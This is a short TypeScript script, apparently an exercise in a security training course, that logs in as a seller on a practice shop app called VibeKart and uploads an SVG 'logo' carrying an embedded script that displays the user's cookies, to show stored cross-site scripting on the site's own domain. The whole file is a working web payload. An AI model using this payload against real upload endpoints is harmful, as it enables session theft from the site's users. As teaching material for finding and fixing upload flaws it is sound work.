// Day 7 · Break it: upload an SVG "image" with a script inside.
// Usage: npm run attack:day07-svg-upload
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";
import { BASE_URL } from "../checks/lib/target";

async function main() {
  start("Day 7 · SVG with a script");
  const seller = await loginAs("seller");
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="60"><text y="30">Nice logo</text><script>alert("Script from an uploaded image! Cookies: " + document.cookie)</script></svg>`;
  const form = new FormData();
  form.append("file", new Blob([svg], { type: "image/svg+xml" }), "logo.svg");
  const reply = await request("/api/uploads", { method: "POST", body: form, session: seller });
  console.log(`Uploaded logo.svg → ${reply.status}`);
  if (reply.json?.url) console.log(`Open ${BASE_URL}${reply.json.url} in your browser: the script runs on VibeKart's own domain.`);
  process.exit(0);
}

main();
